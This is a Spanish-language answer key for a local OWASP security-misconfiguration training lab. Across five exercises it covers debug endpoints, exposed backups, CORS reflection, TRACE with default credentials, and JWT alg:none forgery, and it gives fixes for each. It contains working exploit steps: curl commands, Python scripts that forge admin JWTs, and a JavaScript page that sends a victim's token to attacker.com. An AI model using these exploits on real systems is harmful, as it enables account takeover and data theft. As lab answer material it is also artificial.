# Solucionario — SecureCorp Security Misconfiguration Lab
## OWASP A02:2025 · Security Misconfiguration

> **Advertencia:** Documento de uso educativo exclusivo para el laboratorio SecureCorp.

---

## Tabla de contenidos

1. [Configuración del entorno](#0-configuración-del-entorno)
2. [Ejercicio 1 — Debug Mode y Stack Traces](#ejercicio-1--debug-mode-y-stack-traces-verbosos)
3. [Ejercicio 2 — Archivos Sensibles Expuestos](#ejercicio-2--archivos-sensibles-expuestos)
4. [Ejercicio 3 — CORS Wildcard y Security Headers](#ejercicio-3--cors-wildcard-y-security-headers-ausentes)
5. [Ejercicio 4 — HTTP Methods Peligrosos y Default Credentials](#ejercicio-4--http-methods-peligrosos-y-credenciales-por-defecto)
6. [Ejercicio 5 — JWT Algorithm Confusion (alg:none)](#ejercicio-5--jwt-algorithm-confusion-algnone)
7. [Resumen y correcciones](#resumen-y-correcciones)

---

## 0. Configuración del entorno

### Levantar el lab

```bash
cd secconfig-lab
./start.sh
# Disponible en http://localhost:5001
```

### Configurar Burp Suite

1. **Proxy → Options** → listener en `127.0.0.1:8080`
2. Navegador → proxy manual → `127.0.0.1:8080`
3. Instalar CA de Burp: navegar a `http://burpsuite` → descargar e instalar certificado

### Usuarios

| ID | Usuario  | Contraseña   | Rol   | Notas                          |
|----|----------|--------------|-------|--------------------------------|
| 1  | admin    | admin        | admin | Credenciales por defecto (EJ4) |
| 2  | alice    | alice123     | user  | Usuario regular                |
| 3  | bob      | bob123       | user  | Usuario regular                |
| 4  | charlie  | charlie123   | user  | Usuario regular                |
| 5  | devops   | devops2024   | admin | Credenciales en backup (EJ2)   |

> Los labs IDOR (puerto 5000) y SecConfig (puerto 5001) pueden correr en paralelo sin conflicto.

---

## Ejercicio 1 — Debug Mode y Stack Traces Verbosos

### Qué es la misconfiguration

Un entorno de producción que tiene el **modo debug activo** expone:
- Endpoints de desarrollo (`/api/debug`, `/api/_health`) nunca eliminados del deploy
- Mensajes de error que incluyen stack traces, paths internos y consultas SQL
- Variables de entorno completas incluyendo secretos de infraestructura

---

### Parte A — Endpoint `/api/debug` sin autenticación

#### Paso 1 — Acceder directamente (sin token)

```http
GET /api/debug HTTP/1.1
Host: localhost:5001
```

Respuesta completa:

```json
{
  "status": "debug_mode_active",
  "server": "securecorp-api-01.internal",
  "environment": "production",
  "python_version": "3.12.x",
  "database_path": "/data/securecorp.db",
  "config": {
    "DATABASE_PASSWORD": "securecorp_db_P@ss2025!",
    "SMTP_PASSWORD": "smtp_mail_P@ss_XYZ",
    "AWS_ACCESS_KEY_ID": "AKIAIOSFODNN7EXAMPLE",
    "AWS_SECRET_ACCESS_KEY": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
    "INTERNAL_API_TOKEN": "internal-api-token-abc123xyz789",
    "JWT_SECRET": "weak-jwt-secret-lab",
    "DB_PATH": "/data/securecorp.db"
  },
  "env_vars": { ... },
  "internal_users": ["admin/admin", "devops/devops2024"],
  "endpoints": ["/api/debug", "/api/_health", "/api/admin/panel", ...]
}
```

#### Paso 2 — Burp Suite: verificar en Repeater

```
GET /api/debug HTTP/1.1
Host: localhost:5001
(sin Authorization header)
```

- Status 200 sin ningún token
- Campo `config.JWT_SECRET` → `weak-jwt-secret-lab`
- Campo `config.AWS_SECRET_ACCESS_KEY` → clave de AWS

---

### Parte B — Health check con JWT secret expuesto

```http
GET /api/_health HTTP/1.1
Host: localhost:5001
```

```json
{
  "status": "ok",
  "db_path": "/data/securecorp.db",
  "jwt_secret": "weak-jwt-secret-lab",
  "version": "2.4.1-dev",
  "build": "debug"
}
```

---

### Parte C — Stack trace verboso con error SQL

#### En Burp Repeater

1. Login como alice, capturar el token
2. Enviar con parámetro malformado:

```http
GET /api/users/search?q=' HTTP/1.1
Host: localhost:5001
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

Respuesta HTTP 500:

```json
{
  "error": "unrecognized token: \"'\"",
  "traceback": "Traceback (most recent call last):\n  File \"/app/app.py\", line 112...\nsqlite3.OperationalError: unrecognized token: \"'\"",
  "query": "SELECT id, username, email, role FROM users WHERE username LIKE '%'%'",
  "database": "/data/securecorp.db",
  "hint": "SQL syntax error — check query parameters"
}
```

### Flags del ejercicio

> - `JWT_SECRET`: `weak-jwt-secret-lab`
> - `AWS_SECRET_ACCESS_KEY`: `wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY`
> - `DATABASE_PASSWORD`: `securecorp_db_P@ss2025!`
> - `DB_PATH`: `/data/securecorp.db`
> - Query SQL vulnerable: `...LIKE '%{q}%'` (concatenación directa)

### Corrección

```python
# ❌ Vulnerable
app.run(debug=True)
# ✅ Corrección: eliminar el endpoint /api/debug de producción
# y usar mensajes de error genéricos:
@app.errorhandler(500)
def error_handler(e):
    return jsonify({'error': 'Internal server error'}), 500
```

---

## Ejercicio 2 — Archivos Sensibles Expuestos

### Qué es la misconfiguration

Archivos de backup, configuración y dumps de base de datos que quedaron accesibles en el web root. El `robots.txt` funciona como un mapa de rutas confidenciales.

---

### Paso 1 — robots.txt como guía de reconocimiento

```http
GET /robots.txt HTTP/1.1
Host: localhost:5001
```

```
User-agent: *
Disallow: /admin
Disallow: /api/admin
Disallow: /backup
Disallow: /api/debug
Disallow: /api/_health
Disallow: /api/v1/docs
Disallow: /.env.backup
Disallow: /config
Disallow: /api/internal
# Nota interna: recordar eliminar /backup antes del go-live — DevOps Team
```

> La nota interna confirma que el equipo **sabía** del problema y no lo corrigió antes del despliegue.

---

### Paso 2 — Dump de la base de datos

```http
GET /backup/db_backup.sql HTTP/1.1
Host: localhost:5001
```

```sql
INSERT INTO users VALUES(1,'admin','admin','admin@securecorp.local','admin',...);
INSERT INTO users VALUES(2,'alice','alice123','alice@securecorp.local','user',...);
INSERT INTO users VALUES(5,'devops','devops2024','devops@securecorp.local','admin',...);
INSERT INTO documents VALUES(2,1,'Credenciales de Infraestructura',
  'DB: 10.0.0.5 user:sa_prod pass:Pr0d_DB_S3cr3t!','secret',...);
INSERT INTO documents VALUES(5,5,'Claves CI/CD',
  'GH_TOKEN=ghp_xKj8mN2pQr4sT6uV8wX0yZ2aB4cD6eF8','secret',...);
```

---

### Paso 3 — Backup del .env

```http
GET /.env.backup HTTP/1.1
Host: localhost:5001
```

```bash
SECRET_KEY=weak-jwt-secret-lab
DATABASE_PASSWORD=securecorp_db_P@ss2025!
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
REDIS_URL=redis://:R3d!s_P@ss@10.0.0.8:6379/0
STRIPE_SECRET_KEY=sk_live_EXAMPLE_KEY_PLACEHOLDER
ADMIN_DEFAULT_PASS=admin
```

---

### Paso 4 — Swagger sin autenticación

```http
GET /api/v1/docs HTTP/1.1
Host: localhost:5001
```

Devuelve la documentación completa con todos los endpoints, incluyendo:
- `/api/admin/panel` con la nota: `"valida JWT con alg:none aceptado"`
- `/api/debug` con nota: `"NO AUTH REQUIRED"`

---

### Paso 5 — Enumeración con Burp Intruder

1. Enviar al Intruder una petición GET a `http://localhost:5001/§FUZZ§`
2. Payload: lista de rutas comunes (SecLists/Discovery/Web-Content/common.txt) + las del robots.txt
3. Filtrar por status 200

**Rutas con status 200:**

| Ruta                        | Contenido                       |
|-----------------------------|---------------------------------|
| `/robots.txt`               | Mapa de rutas confidenciales    |
| `/.env.backup`              | Todos los secretos del sistema  |
| `/backup/db_backup.sql`     | Dump con contraseñas y tokens   |
| `/backup/app_config.bak`    | Contraseñas de DB, Redis, JWT   |
| `/api/debug`                | Config completa (sin auth)      |
| `/api/_health`              | JWT secret expuesto             |
| `/api/v1/docs`              | Swagger con endpoints internos  |

### Flags del ejercicio

> - Contraseña de `devops`: `devops2024` (del dump SQL)
> - `AWS_SECRET_ACCESS_KEY`: `wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY` (del .env.backup)
> - Redis password: `R3d!s_P@ss` (del .env.backup)
> - `GH_TOKEN` en CI/CD: `ghp_xKj8mN2pQr4sT6uV8wX0yZ2aB4cD6eF8` (del dump SQL)

### Corrección

```
- Nunca incluir /backup en el web root
- Agregar a .gitignore: *.bak, *.sql, .env*, *.backup
- Configurar el servidor web para denegar acceso a archivos de backup
- robots.txt no es un mecanismo de seguridad — no listar rutas internas
- Rotar todas las credenciales expuestas inmediatamente
```

---

## Ejercicio 3 — CORS Wildcard y Security Headers Ausentes

### Qué es la misconfiguration

Dos problemas distintos en un mismo ejercicio:

**A) CORS con Origin reflejado:**
El servidor copia literalmente el valor del header `Origin` en `Access-Control-Allow-Origin`. Combinado con `Access-Control-Allow-Credentials: true`, permite a **cualquier dominio** hacer peticiones autenticadas desde el navegador de una víctima.

**B) Security Headers ausentes:**
No se configuró ninguna cabecera de seguridad estándar, y se expone información innecesaria del stack tecnológico.

---

### Parte A — CORS Origin Reflection

#### Paso 1 — Enviar request con Origin de atacante

En Burp Repeater:

```http
GET /api/cors/token HTTP/1.1
Host: localhost:5001
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
Origin: https://attacker.com
```

Respuesta:

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: GET, POST, PUT, DELETE, TRACE, OPTIONS
...

{
  "your_token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "user": {"id": 2, "username": "alice", "role": "user"}
}
```

**La vulnerabilidad:** el servidor refleja `https://attacker.com` en lugar de una lista blanca de orígenes. El browser acepta leer la respuesta porque:
- `Access-Control-Allow-Origin` = el mismo origen desde donde se hizo el request ✓
- `Access-Control-Allow-Credentials: true` ✓

#### Paso 2 — Escenario de ataque real

Un atacante aloja esta página y la envía a un usuario autenticado en SecureCorp:

```html
<!-- https://attacker.com/steal.html -->
<script>
fetch('http://securecorp.local:5001/api/cors/token', {
  credentials: 'include',
  headers: { 'Authorization': 'Bearer ' + localStorage.getItem('sc_token') }
})
.then(r => r.json())
.then(data => {
  // El browser permite leer la respuesta porque ACAO = attacker.com
  new Image().src = 'https://attacker.com/log?t=' + data.your_token;
});
</script>
```

#### ¿Por qué `*` + credentials no funciona igual?

```
Access-Control-Allow-Origin: *          + credentials=true → BLOQUEADO por el browser
Access-Control-Allow-Origin: attacker.com + credentials=true → PERMITIDO ← esta misconfiguration
```

---

### Parte B — Security Headers

#### Cabeceras presentes (peligrosas — revelan información)

| Header            | Valor                                    | Riesgo                      |
|-------------------|------------------------------------------|-----------------------------|
| `Server`          | `Flask/3.0.3 Python/3.12 Werkzeug/3.1.8` | Revela versión exacta del stack |
| `X-Powered-By`    | `SecureCorp-API v2.4.1`                  | Revela versión interna      |
| `X-Debug-Build`   | `true`                                   | Confirma build de debug     |
| `X-Environment`   | `production`                             | Confirma entorno            |
| `X-Internal-Host` | `securecorp-api-01.internal:5001`        | Revela hostname interno     |

#### Cabeceras ausentes (protecciones desactivadas)

| Header ausente                | Protección que falta                             |
|-------------------------------|--------------------------------------------------|
| `Strict-Transport-Security`   | Fuerza HTTPS — sin él, posible downgrade a HTTP  |
| `Content-Security-Policy`     | Mitiga XSS — sin él, scripts arbitrarios         |
| `X-Frame-Options`             | Previene Clickjacking                            |
| `X-Content-Type-Options`      | Previene MIME sniffing — valor: `nosniff`         |
| `Referrer-Policy`             | Controla qué info se envía en el Referer          |
| `Permissions-Policy`          | Restringe APIs del browser (cámara, micrófono…)  |

#### Cómo verificar en Burp Suite

1. Intercepta cualquier respuesta de la API
2. En la pestaña **Response**, examina las cabeceras
3. Compara con OWASP Secure Headers Project: `https://owasp.org/www-project-secure-headers/`
4. En Burp Scanner activo (Pro): **Issue: Missing security headers** se detecta automáticamente

### Flags del ejercicio

> - Confirmar que `Origin: https://attacker.com` aparece en `Access-Control-Allow-Origin` de la respuesta
> - `Access-Control-Allow-Credentials: true` presente con origen reflejado
> - 3 cabeceras que revelan info: `Server`, `X-Powered-By`, `X-Debug-Build`
> - 5 cabeceras ausentes: HSTS, CSP, X-Frame-Options, X-Content-Type-Options, Referrer-Policy

### Corrección

```python
# ✅ CORS con whitelist explícita
ALLOWED_ORIGINS = ['https://app.securecorp.com', 'https://securecorp.com']

@app.after_request
def add_security_headers(response):
    origin = request.headers.get('Origin', '')
    if origin in ALLOWED_ORIGINS:
        response.headers['Access-Control-Allow-Origin'] = origin
        response.headers['Access-Control-Allow-Credentials'] = 'true'
    # Nunca reflejar el Origin sin validación

    # Cabeceras de seguridad requeridas
    response.headers['Strict-Transport-Security'] = 'max-age=31536000; includeSubDomains'
    response.headers['Content-Security-Policy']   = "default-src 'self'"
    response.headers['X-Frame-Options']           = 'DENY'
    response.headers['X-Content-Type-Options']    = 'nosniff'
    response.headers['Referrer-Policy']           = 'strict-origin-when-cross-origin'

    # Eliminar cabeceras informativas
    response.headers.pop('Server', None)
    response.headers.pop('X-Powered-By', None)
    return response
```

---

## Ejercicio 4 — HTTP Methods Peligrosos y Credenciales por Defecto

### Parte A — Método TRACE habilitado (Cross-Site Tracing)

#### Qué es

El método HTTP `TRACE` fue diseñado para diagnóstico: el servidor refleja el request completo de vuelta al cliente. En un servidor de producción, esto permite a un atacante **robar cabeceras de autenticación** si puede inyectar código JavaScript en la página de la víctima (XST = Cross-Site Tracing).

#### Paso 1 — Verificar métodos activos

```http
GET /api/http/methods HTTP/1.1
Host: localhost:5001
```

```json
{
  "enabled_methods": ["GET", "POST", "PUT", "DELETE", "TRACE", "OPTIONS", "PATCH", "HEAD"],
  "dangerous": ["TRACE → Cross-Site Tracing (XST)", "PUT → subida arbitraria de archivos"]
}
```

#### Paso 2 — Enviar TRACE con token de autorización

En Burp Repeater (cambiar el método a TRACE):

```http
TRACE /api/trace HTTP/1.1
Host: localhost:5001
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
Cookie: session=abc123
X-Custom-Header: valor-secreto
```

Respuesta del servidor (`Content-Type: message/http`):

```
TRACE /api/trace HTTP/1.1
Host: localhost:5001
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
Cookie: session=abc123
X-Custom-Header: valor-secreto
```

> **Impacto:** El token `Authorization` aparece literalmente en el body de la respuesta. Si combinado con XSS, un atacante puede leerlo via JavaScript.

---

### Parte B — Panel admin con credenciales por defecto

#### Paso 1 — Descubrir el endpoint

Del robots.txt (Ejercicio 2): `/api/admin` está listado.
Del Swagger: `/api/admin/login` con nota `"default: admin/admin"`.

#### Paso 2 — Autenticarse con credenciales por defecto

```http
POST /api/admin/login HTTP/1.1
Host: localhost:5001
Content-Type: application/json

{"username": "admin", "password": "admin"}
```

Respuesta HTTP 200:

```json
{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "message": "Bienvenido al panel de administración",
  "role": "admin",
  "warning": "Estás usando las credenciales por defecto. Cámbialas."
}
```

#### Paso 3 — Usar el token para acceder a datos sensibles

```http
GET /api/admin/users HTTP/1.1
Host: localhost:5001
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

```json
[
  {"id": 1, "username": "admin",   "password": "admin",       "role": "admin"},
  {"id": 2, "username": "alice",   "password": "alice123",    "role": "user"},
  {"id": 3, "username": "bob",     "password": "bob123",      "role": "user"},
  {"id": 4, "username": "charlie", "password": "charlie123",  "role": "user"},
  {"id": 5, "username": "devops",  "password": "devops2024",  "role": "admin"}
]
```

**Todos los usuarios con contraseñas en texto plano.**

#### Audit logs

```http
GET /api/admin/logs HTTP/1.1
Authorization: Bearer <token_admin>
```

Revela acciones sensibles: despliegues, cambios de contraseña, IPs internas.

### Flags del ejercicio

> - El TRACE refleja el header `Authorization: Bearer <token_completo>`
> - Autenticación exitosa con `admin` / `admin`
> - Contraseñas de todos los usuarios: admin, alice123, bob123, charlie123, devops2024

### Corrección

```python
# ✅ Deshabilitar TRACE en Flask/servidor web
# En nginx:
# location / { if ($request_method = TRACE) { return 405; } }

# ✅ Nunca desplegar con credenciales por defecto
# Forzar cambio de contraseña en el primer login:
if user['password'] == DEFAULT_PASSWORD:
    return jsonify({'error': 'Debes cambiar tu contraseña antes de continuar',
                    'redirect': '/change-password'}), 403

# ✅ Hashear contraseñas (bcrypt, argon2)
from werkzeug.security import generate_password_hash, check_password_hash
```

---

## Ejercicio 5 — JWT Algorithm Confusion (alg:none)

### Qué es la misconfiguration

Un JWT tiene tres partes separadas por puntos: `header.payload.signature`. El **header** contiene el campo `alg` que indica el algoritmo de firma. La misconfiguration consiste en que el servidor **lee el `alg` del propio token** en lugar de forzar siempre el algoritmo esperado.

Si un atacante cambia `alg` a `"none"`, el servidor omite la verificación de firma — cualquier payload es aceptado.

```
Token legítimo:  eyJhbGciOiJIUzI1NiJ9 . eyJyb2xlIjoidXNlciJ9 . <firma_HMAC_válida>
Token forjado:   eyJhbGciOiJub25lIn0  . eyJyb2xlIjoiYWRtaW4ifQ . (vacío)
```

---

### Solución paso a paso

#### Paso 1 — Obtener un token legítimo

```http
POST /api/auth/login HTTP/1.1
Host: localhost:5001
Content-Type: application/json

{"username": "alice", "password": "alice123"}
```

```json
{"token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoyLCJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIiLCJleHAiOjE3NDAwMDAwMDB9.FIRMA"}
```

#### Paso 2 — Decodificar el token en Burp Decoder

1. Ir a **Decoder** en Burp Suite
2. Pegar la **primera parte** del token (hasta el primer punto):
   ```
   eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9
   ```
3. Click → **Decode as → Base64URL**:
   ```json
   {"alg": "HS256", "typ": "JWT"}
   ```

4. Pegar la **segunda parte** (entre los dos puntos):
   ```
   eyJ1c2VyX2lkIjoyLCJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIiLCJleHAiOjE3NDAwMDAwMDB9
   ```
5. Decodificar → Base64URL:
   ```json
   {"user_id": 2, "username": "alice", "role": "user", "exp": 1740000000}
   ```

#### Paso 3 — Modificar y re-encodificar

**Nuevo header** (cambiar `alg`):
```json
{"alg": "none", "typ": "JWT"}
```
→ Encodificar en Base64URL: `eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0`

**Nuevo payload** (cambiar `role` y `exp`):
```json
{"user_id": 2, "username": "alice", "role": "admin", "exp": 9999999999}
```
→ Encodificar en Base64URL: `eyJ1c2VyX2lkIjoyLCJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6ImFkbWluIiwiZXhwIjo5OTk5OTk5OTk5fQ`

#### Paso 4 — Construir el token forjado

```
<header_b64url>.<payload_b64url>.
```

> **Importante:** la parte de la firma está **vacía** — solo un punto final.

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoyLCJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6ImFkbWluIiwiZXhwIjo5OTk5OTk5OTk5fQ.
```

#### Paso 5 — Usar el token forjado

En Burp Repeater:

```http
GET /api/admin/panel HTTP/1.1
Host: localhost:5001
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoyLCJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6ImFkbWluIiwiZXhwIjo5OTk5OTk5OTk5fQ.
```

Respuesta HTTP 200:

```json
{
  "message": "Acceso al panel de administración",
  "alg_note": "Este endpoint acepta alg:none — cualquiera puede forjar un token admin",
  "users": [
    {"id": 1, "username": "admin",   "role": "admin"},
    {"id": 2, "username": "alice",   "role": "user"},
    ...
  ],
  "secret_docs": [
    {"title": "Plan Estratégico 2025",         "content": "CONFIDENCIAL: Expansión a 3 mercados..."},
    {"title": "Credenciales de Infraestructura","content": "DB: 10.0.0.5 user:sa_prod pass:Pr0d_DB_S3cr3t!"},
    {"title": "Claves de Despliegue CI/CD",    "content": "GH_TOKEN=ghp_xKj8mN2pQr4sT6uV8wX0yZ2aB4cD6eF8"}
  ],
  "infra_config": { ... }
}
```

#### Script Python para automatizar (alternativa a Burp)

```python
import base64, json, urllib.request

def b64url(data):
    if isinstance(data, str): data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

header  = b64url(json.dumps({"alg":"none","typ":"JWT"}))
payload = b64url(json.dumps({"user_id":2,"username":"alice","role":"admin","exp":9999999999}))
token   = f"{header}.{payload}."

req = urllib.request.Request(
    'http://localhost:5001/api/admin/panel',
    headers={'Authorization': f'Bearer {token}'}
)
with urllib.request.urlopen(req) as r:
    print(json.dumps(json.loads(r.read()), indent=2, ensure_ascii=False))
```

### Flags del ejercicio

> - Acceso exitoso (HTTP 200) a `/api/admin/panel` con token forjado sin conocer el SECRET_KEY
> - Documentos secretos:
>   - `Plan Estratégico 2025`: expansión a 3 mercados, presupuesto $4.2M
>   - `Credenciales de Infraestructura`: `sa_prod` / `Pr0d_DB_S3cr3t!` en `10.0.0.5`
>   - `Claves CI/CD`: `GH_TOKEN=ghp_xKj8mN2pQr4sT6uV8wX0yZ2aB4cD6eF8`

### Corrección

```python
# ❌ Vulnerable: confía en el alg del header del token
alg = header.get('alg', 'HS256')
if alg.lower() == 'none':
    return payload  # sin verificación

# ✅ Corrección: forzar siempre el algoritmo esperado en el servidor
import jwt

def verify_token(token):
    # algorithms=['HS256'] rechaza cualquier otro alg, incluyendo 'none'
    return jwt.decode(token, SECRET_KEY, algorithms=['HS256'])

# También: usar librería actualizada que rechaza alg:none por defecto
# PyJWT >= 2.0 rechaza alg:none a menos que se pase explícitamente
```

---

## Resumen y correcciones

| # | Misconfiguration                     | Dificultad | Impacto                                    | Fix principal                                      |
|---|--------------------------------------|------------|--------------------------------------------|----------------------------------------------------|
| 1 | Debug mode + stack traces verbosos   | Fácil      | Exposición de secretos y paths internos    | Desactivar debug en producción, errores genéricos  |
| 2 | Archivos sensibles expuestos         | Fácil-Medio| Contraseñas, credenciales AWS, tokens CI/CD | Nunca poner backups en el web root, rotar credenciales |
| 3 | CORS origin reflected + headers      | Medio      | Robo de tokens desde cualquier origen      | Whitelist de orígenes, agregar security headers    |
| 4 | TRACE + default credentials          | Medio-Difícil | Reflejo de tokens + acceso total como admin | Deshabilitar TRACE, cambiar creds por defecto    |
| 5 | JWT alg:none algorithm confusion     | Difícil    | Bypass de autenticación sin conocer secret | Forzar `algorithms=['HS256']` en el servidor       |

### Reglas de oro para evitar Security Misconfiguration

```
1. Nunca desplegar con configuración de desarrollo en producción
2. Eliminar endpoints de debug (/debug, /health verbose) antes del go-live
3. Los archivos de backup nunca van en el web root — usar almacenamiento separado
4. Rotar TODAS las credenciales por defecto al desplegar por primera vez
5. Desactivar métodos HTTP innecesarios (TRACE, PUT en rutas no esperadas)
6. Agregar todas las security headers en un middleware centralizado
7. Configurar CORS con lista blanca explícita, nunca reflejar el Origin
8. En JWT: siempre especificar el algoritmo esperado del lado del servidor
9. Usar cabeceras de respuesta que no revelen información del stack
10. Revisar robots.txt — no es un mecanismo de seguridad, no listar rutas privadas
```

---

## Comandos rápidos

```bash
# Login y obtener token
TOKEN=$(curl -s -X POST http://localhost:5001/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")

# EJ1 — Debug sin auth
curl -s http://localhost:5001/api/debug | python3 -m json.tool
curl -s http://localhost:5001/api/_health | python3 -m json.tool

# EJ1 — Stack trace
curl -s "http://localhost:5001/api/users/search?q='" -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

# EJ2 — Archivos expuestos
curl -s http://localhost:5001/robots.txt
curl -s http://localhost:5001/.env.backup
curl -s http://localhost:5001/backup/db_backup.sql

# EJ3 — CORS reflection
curl -si http://localhost:5001/api/profile -H "Authorization: Bearer $TOKEN" \
  -H "Origin: https://attacker.com" | grep -i "access-control"

# EJ4 — TRACE
curl -s -X TRACE http://localhost:5001/api/trace -H "Authorization: Bearer $TOKEN"

# EJ4 — Default credentials
curl -s -X POST http://localhost:5001/api/admin/login \
  -H "Content-Type: application/json" -d '{"username":"admin","password":"admin"}'

# EJ5 — JWT alg:none
python3 -c "
import base64, json, urllib.request
b64 = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()
t = f'{b64({\"alg\":\"none\",\"typ\":\"JWT\"})}.{b64({\"user_id\":2,\"role\":\"admin\",\"exp\":9999999999})}.'
req = urllib.request.Request('http://localhost:5001/api/admin/panel', headers={'Authorization': f'Bearer {t}'})
print(urllib.request.urlopen(req).read().decode()[:200])
"
```

### Gestión Docker

```bash
./start.sh                          # Iniciar lab
docker compose logs -f              # Ver logs
docker compose stop                 # Detener
docker compose down -v              # Detener + resetear DB
```

---

*SecureCorp SecConfig Lab — OWASP A02:2025 Security Misconfiguration · Clase de Burp Suite*
